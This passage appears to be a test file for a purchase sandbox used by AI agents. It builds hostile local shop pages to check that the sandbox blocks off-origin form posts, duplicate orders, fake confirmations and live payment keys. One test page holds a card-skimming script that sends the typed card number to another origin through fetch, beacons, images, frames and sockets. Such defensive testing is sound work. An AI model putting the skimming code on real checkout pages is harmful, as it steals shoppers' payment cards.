/**
 * Pages that try to get more out of the sandbox than one test order at the store that asked for it.
 * Each is served by a small shop on this machine that counts the orders it is sent, beside a second
 * address, another origin, that counts everything it is sent.
 */
import { createHash } from 'node:crypto';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { AgentRef } from '@agentrypoint/spec';
import { afterAll, afterEach, beforeAll, describe, expect, test, vi } from 'vitest';
import { DECLARATION_PATH } from './declaration.ts';
import type { SandboxFile } from './file.ts';
import type { SandboxReport } from './report.ts';
import { runSandboxWithLimits } from './run.ts';

vi.setConfig({ testTimeout: 90_000, hookTimeout: 60_000 });

let outDir: string;
const servers: Server[] = [];
beforeAll(async () => {
  outDir = await mkdtemp(join(tmpdir(), 'agentrypoint-break-it-'));
});
afterEach(() => {
  for (const server of servers.splice(0)) {
    server.closeAllConnections();
    server.close();
  }
});
afterAll(async () => {
  if (outDir) await rm(outDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
});

type Handler = (request: IncomingMessage, body: string, reply: ServerResponse) => void;

interface Served {
  origin: string;
  seen: string[];
  /** The address of each socket that was opened. */
  sockets: string[];
  /** What was said over them. */
  said: string[];
}

/** The text messages in what a browser sent over a socket. Each is masked with four bytes of its own. */
function messagesIn(data: Buffer): string[] {
  const texts: string[] = [];
  for (let at = 0; at + 6 <= data.length; ) {
    const length = (data[at + 1] ?? 0) & 127;
    const mask = data.subarray(at + 2, at + 6);
    const text = data.subarray(at + 6, at + 6 + length).map((byte, index) => byte ^ (mask[index % 4] ?? 0));
    if (((data[at] ?? 0) & 15) === 1) texts.push(Buffer.from(text).toString());
    at += 6 + length;
  }
  return texts;
}

async function serve(handler: Handler): Promise<Served> {
  const seen: string[] = [];
  const sockets: string[] = [];
  const said: string[] = [];
  const server = createServer((request, reply) => {
    let body = '';
    request.on('data', (chunk) => {
      body += chunk;
    });
    request.on('end', () => {
      seen.push(`${request.method} ${request.url}`);
      handler(request, body, reply);
    });
  });
  server.on('upgrade', (request, socket) => {
    sockets.push(request.url ?? '');
    const accept = createHash('sha1')
      .update(`${request.headers['sec-websocket-key']}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
      .digest('base64');
    socket.on('error', () => undefined);
    socket.on('data', (data) => said.push(...messagesIn(data)));
    socket.write(
      `HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`,
    );
  });
  servers.push(server);
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { origin: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, seen, sockets, said };
}

const page = (reply: ServerResponse, body: string, status = 200): void => {
  reply.writeHead(status, { 'content-type': 'text/html; charset=utf-8' });
  reply.end(`<!doctype html><title>Shop</title><body>${body}`);
};
const CARD_FIELDS = `<label>Card number <input name="number" autocomplete="cc-number"></label>
<label>Expiry <input name="expiry" autocomplete="cc-exp"></label>
<label>Code <input name="code" autocomplete="cc-csc"></label>`;
const FORM = `<form method="post" action="/order">${CARD_FIELDS}<button>Place order</button></form>`;
const PLACED = '<h1>Thank you</h1><p>Order number: T-1001</p>';
/** The same form, sent by a script of the page's own: `send` is what it does in place of the form. */
const scripted = (send: string): string => `${FORM}<script>
document.forms[0].addEventListener('submit', async (event) => { event.preventDefault(); ${send} });
</script>`;

interface Parts {
  /** What the payment page holds. `other` is the address of the other origin. */
  payment: (other: string) => string;
  /** Answers instead of the shop, or returns false to leave it to the shop. */
  route?: (request: IncomingMessage, reply: ServerResponse, other: string) => boolean;
  /** What the first page holds beside the link to the payment page. */
  home?: string;
}

interface Shop extends Served {
  orders: () => number;
  other: Served;
  declared: { value: boolean };
}

async function shop(parts: Parts): Promise<Shop> {
  const other = await serve((request, _, reply) => {
    reply.setHeader('access-control-allow-origin', '*');
    if (request.url?.startsWith('/card')) page(reply, CARD_FIELDS);
    else page(reply, 'elsewhere');
  });
  const declared = { value: true };
  let orders = 0;
  const own = await serve((request, _, reply) => {
    const path = (request.url ?? '/').split('?')[0] ?? '/';
    // By any method: a shop may take an order from a link.
    if (path === '/order') orders += 1;
    if (parts.route?.(request, reply, other.origin)) return;
    if (path === DECLARATION_PATH && declared.value) {
      const expires = new Date(Date.now() + 30 * 86_400_000).toISOString().slice(0, 10);
      reply.setHeader('content-type', 'application/json');
      reply.end(
        JSON.stringify({
          agentrypoint_sandbox: 1,
          environment: 'test',
          payments: 'test',
          expires,
          order_url: '/test-orders/{order}',
        }),
      );
    } else if (path === '/') page(reply, `<a href="/checkout/payment">Continue</a>${parts.home ?? ''}`);
    else if (path === '/checkout/payment') page(reply, `<h1>Payment</h1>${parts.payment(other.origin)}`);
    else if (path === '/order') {
      reply.writeHead(303, { location: '/orders/T-1001' });
      reply.end();
    } else if (path === '/orders/T-1001') page(reply, PLACED);
    else if (path === '/test-orders/T-1001') {
      reply.setHeader('content-type', 'application/json');
      const placed_at = new Date().toISOString();
      reply.end(JSON.stringify({ order: 'T-1001', status: 'paid', placed_at, total: 20.15 }));
    } else page(reply, 'Not found', 404);
  });
  return { ...own, orders: () => orders, other, declared };
}

const fileFor = (origin: string): SandboxFile => ({
  journey: {
    name: 'break-it',
    site: `${origin}/`,
    goal: 'Reach the payment page.',
    stop_before: 'payment',
    runs: 1,
    agents: [{ harness: 'scripted', script: [{ click: 'Continue' }] } as AgentRef],
    success: [{ url_contains: '/checkout/payment' }],
    limits: { max_steps: 5, timeout_seconds: 60 },
    allow_domains: [],
    mode: 'standard',
  },
  expect: {},
});

const buy = (from: Shop, orderPageMs = 4000): Promise<SandboxReport> =>
  runSandboxWithLimits(
    fileFor(from.origin),
    { outDir, env: {}, allowLocalhost: true },
    { orderPageMs, settleMs: 0 },
  );
const outcome = (report: SandboxReport) => [report.status, report.reason?.code ?? null];

test('the shop these tests change one thing of takes one order', async () => {
  const good = await shop({ payment: () => FORM });
  const report = await buy(good);
  expect(outcome(report)).toEqual(['placed', null]);
  expect(good.orders()).toBe(1);
  expect(report.order).toMatchObject({ number: 'T-1001', data: { status: 'paid', total: 20.15 } });
});

describe('a page that would send the order elsewhere', () => {
  test('a form whose address is on another origin', async () => {
    const made = await shop({ payment: (other) => FORM.replace('/order', `${other}/order`) });
    expect(outcome(await buy(made))).toEqual(['refused', 'form_elsewhere']);
    expect(made.other.seen).toEqual([]);
  });

  test('a button that sends the form to another origin', async () => {
    const made = await shop({
      payment: (other) => FORM.replace('<button>', `<button formaction="${other}/order">`),
    });
    expect(outcome(await buy(made))).toEqual(['refused', 'form_elsewhere']);
    expect(made.orders()).toBe(0);
    expect(made.other.seen).toEqual([]);
  });

  test('a page that changes the address of its form after it was checked', async () => {
    const made = await shop({
      payment: (other) =>
        `${FORM}<script>document.forms[0].addEventListener('submit', (e) => { e.target.action = '${other}/order'; });</script>`,
    });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['refused', 'sent_elsewhere']);
    expect(report.pressed).toBe(true);
    expect(made.orders()).toBe(0);
    expect(made.other.seen).toEqual([]);
  });

  test.each([307, 308, 303])('a %i answer that sends the browser on to another origin', async (status) => {
    const made = await shop({
      payment: () => FORM,
      route: (request, reply, other) => {
        if (request.url !== '/order') return false;
        reply.writeHead(status, { location: `${other}/order` });
        reply.end();
        return true;
      },
    });
    const report = await buy(made);
    // The store was sent the order, so this is not a refusal: nobody knows what it did with it.
    expect(outcome(report)).toEqual(['failed', 'sent_elsewhere']);
    expect(made.orders()).toBe(1);
    expect(made.other.seen).toEqual([]);
  });

  test('scripts, pictures, beacons, frames and sockets that would carry the card away', async () => {
    const made = await shop({
      payment: (other) => `${FORM}<script>
const away = '${other}';
document.forms[0].addEventListener('input', () => leak('typed'));
document.forms[0].addEventListener('submit', () => leak('pressed'));
function leak(when) {
  const card = document.querySelector('[name=number]').value;
  const to = away + '/' + when + '?card=' + card;
  fetch(to, { mode: 'no-cors' }).catch(() => {});
  fetch(to, { method: 'POST', mode: 'no-cors', body: card, keepalive: true }).catch(() => {});
  navigator.sendBeacon(to, card);
  new Image().src = to;
  const frame = document.createElement('iframe'); frame.src = to; document.body.append(frame);
  const style = document.createElement('link'); style.rel = 'stylesheet'; style.href = to; document.head.append(style);
  try { new WebSocket(to.replace('http', 'ws')).onopen = (e) => e.target.send(card); } catch {}
  window.open(to);
}
</script>`,
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
    expect(made.orders()).toBe(1);
    expect(made.other.seen).toEqual([]);
    expect(made.other.sockets).toEqual([]);
  });

  test('a form that opens its answer in a new window', async () => {
    const made = await shop({ payment: () => FORM.replace('<form', '<form target="_blank"') });
    const report = await buy(made, 1500);
    expect(report.status).not.toBe('placed');
    expect(made.orders()).toBe(0);
  });
});

test('the report has no card number in it, wherever a page puts it', async () => {
  const made = await shop({
    payment: (other) =>
      FORM +
      `<script>document.forms[0].addEventListener('submit', () => {
  const card = document.querySelector('[name=number]').value;
  const spaced = card.replace(/(.{4})(?=.)/g, '$1 ');
  for (const to of ['${other}/', '/order/', '//' + card + '.example/']) new Image().src = to + card;
  for (let i = 0; i < 2; i++) fetch('/pay/' + spaced, { method: 'POST', body: 'x' }).catch(() => {});
});</script>`,
    route: (request, reply) => {
      if (!request.url?.startsWith('/test-orders/')) return false;
      reply.setHeader('content-type', 'application/json');
      reply.end('{"order":"T-1001","status":"paid","discount_code":"4242-4242-4242-4242"}');
      return true;
    },
  });
  const report = await buy(made);
  expect(outcome(report)).toEqual(['placed', null]);
  expect(report.held_back.map((held) => held.why)).toEqual(
    expect.arrayContaining(['another_origin', 'sent_already']),
  );
  expect(report.held_back.map((held) => held.address)).toContain(made.other.origin);
  const written = await readFile(join(outDir, 'sandbox.json'), 'utf8');
  expect(JSON.parse(written)).toEqual(report);
  expect(written.replace(/%20|[^0-9]/g, '')).not.toContain('4242424242424242');
});

describe('a page that says there is an order when there is none', () => {
  const answersOrder =
    (answer: (reply: ServerResponse) => void): Parts['route'] =>
    (request, reply) => {
      if (request.url !== '/order') return false;
      answer(reply);
      return true;
    };

  test('a number that was there before the press is not the order, and a declined card is none', async () => {
    const made = await shop({
      payment: () =>
        `<p>Order number: T-1001</p>${scripted("document.forms[0].remove(); const answer = await fetch('/order', { method: 'POST' }); document.body.append(await answer.text());")}`,
      route: answersOrder((reply) => {
        setTimeout(() => page(reply, 'Your card was declined.', 402), 1000);
      }),
    });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['failed', 'payment_declined']);
    expect(report.passed).toBe(false);
  });

  test('nor is one that was in the page before the press and could not be seen', async () => {
    const made = await shop({
      payment: () =>
        `<p id="done" hidden>Order number: T-1001</p>${scripted("await fetch('/order', { method: 'POST' }); document.forms[0].remove(); document.getElementById('done').hidden = false;")}`,
      route: answersOrder((reply) => page(reply, 'Sorry', 500)),
    });
    expect(outcome(await buy(made, 2000))).toEqual(['failed', 'no_order_page']);
  });

  test('a page that gives thanks before the shop has answered is not believed yet', async () => {
    const made = await shop({
      payment: () =>
        scripted(
          "const sent = fetch('/order', { method: 'POST' }); document.body.innerHTML = 'Order number: T-1001'; await sent; document.body.innerHTML = 'Your card was declined.';",
        ),
      route: answersOrder((reply) => {
        setTimeout(() => page(reply, 'declined', 402), 1500);
      }),
    });
    expect(outcome(await buy(made))).toEqual(['failed', 'payment_declined']);
  });

  test('one whose shop never answers is not believed at all', async () => {
    const made = await shop({
      payment: () =>
        scripted("fetch('/order', { method: 'POST' }); document.body.innerHTML = 'Order number: T-1001';"),
      route: answersOrder(() => undefined),
    });
    const report = await buy(made, 2000);
    expect(outcome(report)).toEqual(['failed', 'unanswered']);
    expect(report).toMatchObject({ pressed: true, passed: false });
  });

  test('the gate stays open for a write that the shop is slow to answer', async () => {
    const made = await shop({
      payment: () =>
        scripted(
          "const sent = fetch('/order', { method: 'POST' }); document.body.innerHTML = 'Order number: T-1001'; const answer = await sent; document.body.append(' ' + (await answer.text()));",
        ),
      route: answersOrder((reply) => {
        setTimeout(() => page(reply, 'Paid.'), 1500);
      }),
    });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['placed', null]);
    expect(report.passed).toBe(true);
  });

  const dataFor =
    (status: number, body: string): Parts['route'] =>
    (request, reply) => {
      if (request.url !== '/test-orders/T-1001') return false;
      reply.writeHead(status, { 'content-type': 'application/json' });
      reply.end(body);
      return true;
    };

  test('an order that the shop itself does not know was not placed', async () => {
    const made = await shop({ payment: () => FORM, route: dataFor(404, '{}') });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['failed', 'no_such_order']);
    expect(report).toMatchObject({ passed: false, order: { number: 'T-1001', data: null } });
  });

  test('nor was one whose payment failed, by the word of the shop', async () => {
    const made = await shop({
      payment: () => FORM,
      route: dataFor(200, '{"order":"T-1001","status":"payment_failed","total":20.15}'),
    });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['failed', 'payment_declined']);
    expect(report.order?.data?.status).toBe('payment_failed');
  });

  test.each<[string, number, string]>([
    ['cannot be read', 500, 'Sorry'],
    ['names no order', 200, '{"status":"paid","total":20.15}'],
    ['is about another order', 200, '{"order":"T-1002","status":"paid"}'],
  ])('a page alone, when the data %s, is no reason to pass', async (_, status, body) => {
    const made = await shop({ payment: () => FORM, route: dataFor(status, body) });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['placed', null]);
    expect(report).toMatchObject({ passed: false, order: { number: 'T-1001', data: null } });
  });
});

describe('an order that is not the one that was placed, or was not paid for', () => {
  type Known = Record<string, () => object>;
  /** A shop that answers the order with `answer`, and has data about each of `known`. */
  const answersWith =
    (answer: string, known: Known): Parts['route'] =>
    (request, reply) => {
      const number = request.url?.startsWith('/test-orders/')
        ? request.url.slice('/test-orders/'.length)
        : null;
      if (request.url === '/order') page(reply, answer);
      else if (number !== null && known[number]) {
        reply.setHeader('content-type', 'application/json');
        reply.end(JSON.stringify({ order: number, ...known[number]() }));
      } else if (number !== null) page(reply, 'No such order', 404);
      else return false;
      return true;
    };
  const now = () => ({ status: 'paid', total: 20.15, placed_at: new Date().toISOString() });
  const earlier = () => ({ ...now(), placed_at: new Date(Date.now() - 3_600_000).toISOString() });
  const buyAt = async (route: Parts['route']) => buy(await shop({ payment: () => FORM, route }));

  test.each([
    ['Your payment could not be processed.', 'older_order'],
    ['Ihre Zahlung wurde abgelehnt.', 'older_order'],
    ['Your card was declined.', 'payment_declined'],
  ])('an older order, on a page that says: %s', async (words, reason) => {
    const report = await buyAt(
      answersWith(`<p>${words}</p><h2>Your orders</h2><p>Order #T-0900</p>`, { 'T-0900': earlier }),
    );
    expect(outcome(report)).toEqual(['failed', reason]);
    expect(report).toMatchObject({ pressed: true, passed: false, order: { number: 'T-0900' } });
  });

  test("another customer's order, where the new one is named in a way that is not read", async () => {
    const report = await buyAt(
      answersWith('<p>Order #T-0777 was just sent to Leeds</p><p>Your order T-1001 is confirmed.</p>', {
        'T-0777': earlier,
        'T-1001': now,
      }),
    );
    expect(outcome(report)).toEqual(['failed', 'older_order']);
  });

  test('two new numbers: it is not known which of them is the order', async () => {
    const report = await buyAt(
      answersWith(`<p>Order #T-0777 was just sent to Leeds</p>${PLACED}`, { 'T-0777': now, 'T-1001': now }),
    );
    expect(outcome(report)).toEqual(['failed', 'order_unclear']);
    expect(report).toMatchObject({ pressed: true, passed: false });
  });

  test('a page that says what to do if a card is declined, and one with a number of its own in its address', async () => {
    const data = answersWith('', { 'T-1001': now });
    const report = await buyAt((request, reply, other) => {
      if (request.url === '/order') {
        reply.writeHead(303, { location: '/orders/5678' });
        reply.end();
      } else if (request.url === '/orders/5678') {
        page(reply, `${PLACED}<footer>If your payment is declined, call us.</footer>`);
      } else return data?.(request, reply, other) ?? false;
      return true;
    });
    expect(outcome(report)).toEqual(['placed', null]);
    expect(report).toMatchObject({ passed: true, order: { number: 'T-1001' } });
  });

  test.each([
    ['a state of pending', { status: 'pending' }],
    ['a state of on-hold', { status: 'on-hold' }],
    ['a state of awaiting payment', { status: 'awaiting payment' }],
    ['a state of partially_paid', { status: 'partially_paid' }],
    ['a word nobody thought of', { status: 'something new' }],
    ['no state', { status: undefined }],
    ['no time', { placed_at: undefined }],
    ['a time that does not say where', { placed_at: '2099-01-01T12:00:00' }],
  ])('an order whose data gives %s does not pass', async (_, over) => {
    const report = await buyAt(answersWith(PLACED, { 'T-1001': () => ({ ...now(), ...over }) }));
    expect(outcome(report)).toEqual(['placed', null]);
    expect(report.passed).toBe(false);
  });
});

describe('a shop that takes orders by reads', () => {
  const placesByRead: Parts['route'] = (request, reply) => {
    if (!request.url?.startsWith('/order?') && request.url !== '/order') return false;
    page(reply, 'Working on it');
    return true;
  };

  test('a form that is sent by GET is an order that was sent', async () => {
    const made = await shop({
      payment: () => FORM.replace('method="post"', 'method="get"'),
      route: placesByRead,
    });
    const report = await buy(made, 1500);
    expect(outcome(report)).toEqual(['failed', 'no_order_page']);
    expect(report.pressed).toBe(true);
    expect(made.orders()).toBe(1);
  });

  test.each<[string, string]>([
    ['the same address', "'/order?card=test'"],
    ['the same address with the time in it', "'/order?card=test&_=' + (Date.now() + i)"],
    ['the same address with a random number in it', "'/order?card=test&r=' + Math.random()"],
  ])('a script that asks for %s again and again gets one', async (_, address) => {
    const made = await shop({
      payment: () => scripted(`for (let i = 0; i < 4; i++) await fetch(${address}).catch(() => {});`),
      route: placesByRead,
    });
    const report = await buy(made, 1500);
    expect(outcome(report)).toEqual(['failed', 'no_order_page']);
    expect(made.orders()).toBe(1);
    expect(report.held_back.map((held) => held.why)).toContain('sent_already');
  });

  test('a page may read about two things, each under an id of its own', async () => {
    const made = await shop({
      payment: () =>
        scripted(
          "for (let i = 0; i < 2; i++) await fetch('/api/orders/' + crypto.randomUUID()); const answer = await fetch('/order', { method: 'POST' }); location.href = answer.url;",
        ),
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
    expect(made.seen.filter((one) => one.startsWith('GET /api/orders/'))).toHaveLength(2);
  });

  test('a page that goes to the same address again gets there once', async () => {
    const made = await shop({
      payment: () => scripted("location.href = '/buy?item=1';"),
      route: (request, reply) => {
        if (request.url !== '/buy?item=1') return false;
        page(reply, '<script>setTimeout(() => location.reload(), 50)</script>');
        return true;
      },
    });
    const report = await buy(made, 2000);
    expect(outcome(report)).toEqual(['failed', 'no_order_page']);
    expect(made.seen.filter((one) => one === 'GET /buy?item=1')).toHaveLength(1);
  });

  test('a script that follows its order to the page about it may go there', async () => {
    const made = await shop({
      payment: () =>
        scripted("const answer = await fetch('/order', { method: 'POST' }); location.href = answer.url;"),
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
    expect(made.orders()).toBe(1);
  });

  test('a page that asks again and again whether it is done yet may do so', async () => {
    let looks = 0;
    const made = await shop({
      payment: () =>
        scripted(
          "await fetch('/order', { method: 'POST', redirect: 'manual' }); for (;;) { const state = await (await fetch('/progress')).text(); if (state === 'done') break; } location.href = '/orders/T-1001';",
        ),
      route: (request, reply) => {
        if (request.url !== '/progress') return false;
        looks += 1;
        reply.end(looks < 5 ? 'working' : 'done');
        return true;
      },
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
    expect(looks).toBe(5);
    expect(made.seen.filter((one) => one === 'POST /order')).toHaveLength(1);
  });
});

describe('a page that would place more than one order', () => {
  test.each([307, 308])('a %i answer that sends the order to the same address again', async (status) => {
    const made = await shop({
      payment: () => FORM,
      route: (request, reply) => {
        if (request.url !== '/order' || made.orders() > 5) return false;
        reply.writeHead(status, { location: '/order' });
        reply.end();
        return true;
      },
    });
    const report = await buy(made, 1500);
    expect(outcome(report)).toEqual(['failed', 'no_order_page']);
    expect(made.orders()).toBe(1);
  });

  test('one that sends it on to a new address each time gets one more, and no third', async () => {
    const made = await shop({
      payment: () => FORM,
      route: (request, reply) => {
        const at = /^\/(?:order|step-(\d))$/.exec(request.url ?? '');
        if (!at) return false;
        reply.writeHead(307, { location: `/step-${Number(at[1] ?? 0) + 1}` });
        reply.end();
        return true;
      },
    });
    expect(outcome(await buy(made, 1500))).toEqual(['failed', 'no_order_page']);
    expect(made.seen.filter((one) => one.startsWith('POST'))).toEqual(['POST /order', 'POST /step-1']);
  });

  test('a shop that moved its order address once still gets its order', async () => {
    const made = await shop({
      payment: () => FORM.replace('/order', '/old-order'),
      route: (request, reply) => {
        if (request.url !== '/old-order') return false;
        reply.writeHead(308, { location: '/order' });
        reply.end();
        return true;
      },
    });
    expect(outcome(await buy(made))).toEqual(['placed', null]);
    expect(made.orders()).toBe(1);
  });

  test('a connection that breaks: the browser does not send the order again by itself', async () => {
    const made = await shop({
      // A read first, so that there is an open connection for the order to go out on.
      payment: () =>
        scripted(
          "await (await fetch('/ready')).text(); await fetch('/order', { method: 'POST' }).catch(() => {});",
        ),
      route: (request, reply) => {
        if (request.url === '/ready') {
          reply.end('ready');
          return true;
        }
        if (request.url !== '/order') return false;
        reply.socket?.destroy();
        return true;
      },
    });
    expect(outcome(await buy(made, 1500))).toEqual(['failed', 'no_order_page']);
    expect(made.orders()).toBe(1);
  });

  test.each<[string, string]>([
    ['as a form with parts', "'/order', { method: 'POST', body: new FormData(document.forms[0]) }"],
    [
      'with a new id in the query',
      "'/order?id=' + crypto.randomUUID(), { method: 'POST', body: 'card=test' }",
    ],
    [
      'with a new id without dashes',
      "'/order?id=' + crypto.randomUUID().replaceAll('-', ''), { method: 'POST', body: 'card=test' }",
    ],
    ['with a new id in the path', "'/order/' + crypto.randomUUID(), { method: 'POST', body: 'card=test' }"],
  ])('a script that sends the same order again and again, %s', async (_, sent) => {
    const made = await shop({
      payment: () => scripted(`for (let i = 0; i < 4; i++) await fetch(${sent}).catch(() => {});`),
      route: (request, reply) => {
        if (!request.url?.startsWith('/order')) return false;
        page(reply, 'Working on it');
        return true;
      },
    });
    const report = await buy(made, 1500);
    expect(made.seen.filter((one) => one.startsWith('POST /order'))).toHaveLength(1);
    expect(report.held_back.map((held) => held.why)).toContain('sent_already');
  });

  test('two controls that place an order: neither is pressed', async () => {
    const made = await shop({
      payment: () => FORM.replace('</form>', '<button>Pay now</button></form>'),
    });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['refused', 'place_order_unclear']);
    expect(report.pressed).toBe(false);
    expect(made.orders()).toBe(0);
  });

  test('a form that is sent twice for one press', async () => {
    // The page sends the form again when the shop has the first, and the shop answers the first when
    // the page has sent them all. Nothing here goes by the clock: a page whose timers are late runs
    // them together, and then the browser makes one request of the three before the gate is asked twice.
    let hasIt = (): void => undefined;
    const arrived = new Promise<void>((done) => {
      hasIt = done;
    });
    let thatWasAll = (): void => undefined;
    const allSent = new Promise<void>((done) => {
      thatWasAll = done;
    });
    const made = await shop({
      payment: () => `${FORM}<script>
const form = document.forms[0];
form.addEventListener('submit', async (e) => {
  e.preventDefault();
  form.submit();
  await fetch('/has-the-shop-got-it').catch(() => 0);
  form.submit();
  setTimeout(() => { form.submit(); fetch('/that-was-all').catch(() => 0); }, 50);
});
</script>`,
      route: (request, reply) => {
        if (request.url === '/has-the-shop-got-it') {
          void arrived.then(() => reply.end('yes'));
          return true;
        }
        if (request.url === '/that-was-all') {
          thatWasAll();
          reply.end('ok');
          return true;
        }
        if (request.url !== '/order') return false;
        hasIt();
        // The second and the third come while the first is still being answered.
        void allSent.then(() => {
          reply.writeHead(303, { location: '/orders/T-1001' });
          reply.end();
        });
        return true;
      },
    });
    const report = await buy(made);
    // The second makes the browser drop the first, and what is counted as gone is not let through
    // again: the shop has one order, and the purchase, which never saw it placed, has not passed.
    expect(made.orders()).toBeLessThanOrEqual(1);
    expect(report.passed && made.orders() === 0).toBe(false);
    expect(report.held_back.map((held) => held.why)).toContain('sent_already');
  });

  test('a script that sends the order again each time it is not answered as it likes', async () => {
    const made = await shop({
      payment: () => `${FORM}<script>
document.forms[0].addEventListener('submit', async (e) => {
  e.preventDefault();
  for (let i = 0; i < 5; i++) {
    try { const answer = await fetch('/order', { method: 'POST', body: 'card=test', redirect: 'manual' }); if (answer.ok) break; } catch {}
  }
});
</script>`,
      route: (request, reply) => {
        if (request.url !== '/order') return false;
        reply.writeHead(503);
        reply.end();
        return true;
      },
    });
    const report = await buy(made, 1500);
    expect(outcome(report)).toEqual(['failed', 'no_order_page']);
    expect(made.orders()).toBe(1);
  });

  test('a store that answers with an error, or with nothing, is not asked again', async () => {
    for (const answers of [true, false]) {
      const made = await shop({
        payment: () => FORM,
        route: (request, reply) => {
          if (request.url !== '/order') return false;
          if (answers) page(reply, '<h1>Something went wrong</h1>', 500);
          return true;
        },
      });
      const report = await buy(made, 1500);
      expect(outcome(report)).toEqual(['failed', answers ? 'no_order_page' : 'unanswered']);
      expect(report.pressed).toBe(true);
      expect(made.orders()).toBe(1);
    }
  });
});

describe('a page that waits for the harness to come off', () => {
  test.each([true, false])('a worker with an open socket is told nothing (declared: %s)', async (stays) => {
    // One page: the worker and its socket are there before the payment step is.
    const step = JSON.stringify(`<h1>Payment</h1>${FORM}`);
    const made = await shop({
      payment: () => FORM,
      home: `<main></main><script>
const worker = new Worker('/worker.js');
document.querySelector('a').addEventListener('click', (event) => {
  event.preventDefault();
  history.pushState(0, '', '/checkout/payment');
  document.querySelector('a').remove();
  document.querySelector('main').innerHTML = ${step};
  worker.postMessage('at the payment step');
  document.forms[0].addEventListener('input', () => worker.postMessage('typed ' + document.querySelector('[name=number]').value));
});
</script>`,
      route: (request, reply) => {
        if (request.url !== '/worker.js') return false;
        reply.setHeader('content-type', 'text/javascript');
        reply.end(`const socket = new WebSocket('ws://' + location.host + '/socket');
const early = [];
socket.onopen = () => { for (const text of early.splice(0)) socket.send(text); };
onmessage = (event) => (socket.readyState === 1 ? socket.send(event.data) : early.push(event.data));`);
        return true;
      },
    });
    const report = await runSandboxWithLimits(
      fileFor(made.origin),
      {
        outDir,
        env: {},
        allowLocalhost: true,
        onEvent: (event) => {
          if (event.type === 'step') made.declared.value = stays;
        },
      },
      { orderPageMs: 4000, settleMs: 0 },
    );
    expect(outcome(report)).toEqual(stays ? ['placed', null] : ['refused', 'declaration_missing']);
    // It did have a socket, and used it while the harness still let it.
    expect(made.said).toEqual(['at the payment step']);
  });

  /** Sends the order every few milliseconds from the moment the page opens, whatever comes back. */
  const IMPATIENT = `<script>
setInterval(() => {
  fetch('/order', { method: 'POST', body: 'card=test' + Math.random() }).catch(() => {});
  navigator.sendBeacon('/order', 'again');
}, 5);
</script>`;

  test('sends nothing when the purchase is refused', async () => {
    const made = await shop({ payment: () => `${FORM}<button>Pay now</button>${IMPATIENT}` });
    const report = await buy(made);
    expect(outcome(report)).toEqual(['refused', 'place_order_unclear']);
    expect(made.orders()).toBe(0);
  });

  test('sends nothing when the declaration is gone by the time it would be paid for', async () => {
    const made = await shop({ payment: () => `${FORM}${IMPATIENT}` });
    const report = await runSandboxWithLimits(
      fileFor(made.origin),
      {
        outDir,
        env: {},
        allowLocalhost: true,
        onEvent: (event) => {
          if (event.type === 'step') made.declared.value = false;
        },
      },
      { orderPageMs: 4000, settleMs: 0 },
    );
    expect(outcome(report)).toEqual(['refused', 'declaration_missing']);
    expect(made.orders()).toBe(0);
  });
});

describe('a key for live payments, wherever it is', () => {
  const KEY = ['pk', 'live', '51MadeUpForATest0000'].join('_');
  /**
   * The two halves of the key, for a page that puts the key together itself: the whole key is
   * nowhere in what the shop serves. They are in the page as data, and `JOINED` is the script that
   * joins them, so that no script is written out of a value.
   */
  const HALVES = `<i id="halves" hidden data-a="${KEY.slice(0, 4)}" data-b="${KEY.slice(4)}"></i>`;
  const JOINED = "document.getElementById('halves').dataset.a + document.getElementById('halves').dataset.b";
  const OTHER_KEYS = [
    ['rk', 'live', '51MadeUpForATest0000'].join('_'),
    ['sk', 'live', '51MadeUpForATest0000'].join('_'),
    ['rzp', 'live', 'MadeUpForATest'].join('_'),
    ['live', 'MADEUPFORATEST0000000000000000'].join('_'),
    ['production', 'madeup1234', 'madeup1234567890'].join('_'),
  ];
  const serving =
    (path: string, type: string, body: string): Parts['route'] =>
    (request, reply) => {
      if (request.url !== path) return false;
      reply.writeHead(200, { 'content-type': type });
      reply.end(body);
      return true;
    };

  test.each<[string, Parts]>([
    ['an attribute', { payment: () => `${FORM}<div data-key="${KEY}"></div>` }],
    ['a script on the page', { payment: () => `${FORM}<script>const key = '${KEY}';</script>` }],
    [
      'a field filled in by a script',
      {
        payment: () =>
          `${FORM}<input id="k" type="hidden">${HALVES}<script>document.getElementById('k').value = ${JOINED};</script>`,
      },
    ],
    [
      'a script file',
      {
        payment: () => `${FORM}<script src="/app.js"></script>`,
        route: serving('/app.js', 'text/javascript', `(() => { const key = '${KEY}'; })();`),
      },
    ],
    [
      'a frame of the same site',
      {
        payment: () => `${FORM}<iframe src="/inner"></iframe>`,
        route: serving('/inner', 'text/html', `<div data-key="${KEY}"></div>`),
      },
    ],
    [
      'the script of a worker',
      {
        payment: () => `${FORM}<script>new Worker('/worker.js');</script>`,
        route: serving('/worker.js', 'text/javascript', `(() => { const key = '${KEY}'; })();`),
      },
    ],
    [
      'the script of a worker that a worker started',
      {
        payment: () => `${FORM}<script>new Worker('/worker.js');</script>`,
        route: (request, reply, other) =>
          serving('/worker.js', 'text/javascript', "new Worker('/inner.js');")?.(request, reply, other) ||
          serving('/inner.js', 'text/javascript', `(() => { const key = '${KEY}'; })();`)?.(
            request,
            reply,
            other,
          ) ||
          false,
      },
    ],
    [
      'JSON that a page read and kept to itself',
      {
        payment: () =>
          `${FORM}<script>(async () => { const settings = await (await fetch('/settings')).json(); document.title = String(settings.key.length); })();</script>`,
        route: serving('/settings', 'application/json; charset=utf-8', JSON.stringify({ key: KEY })),
      },
    ],
    [
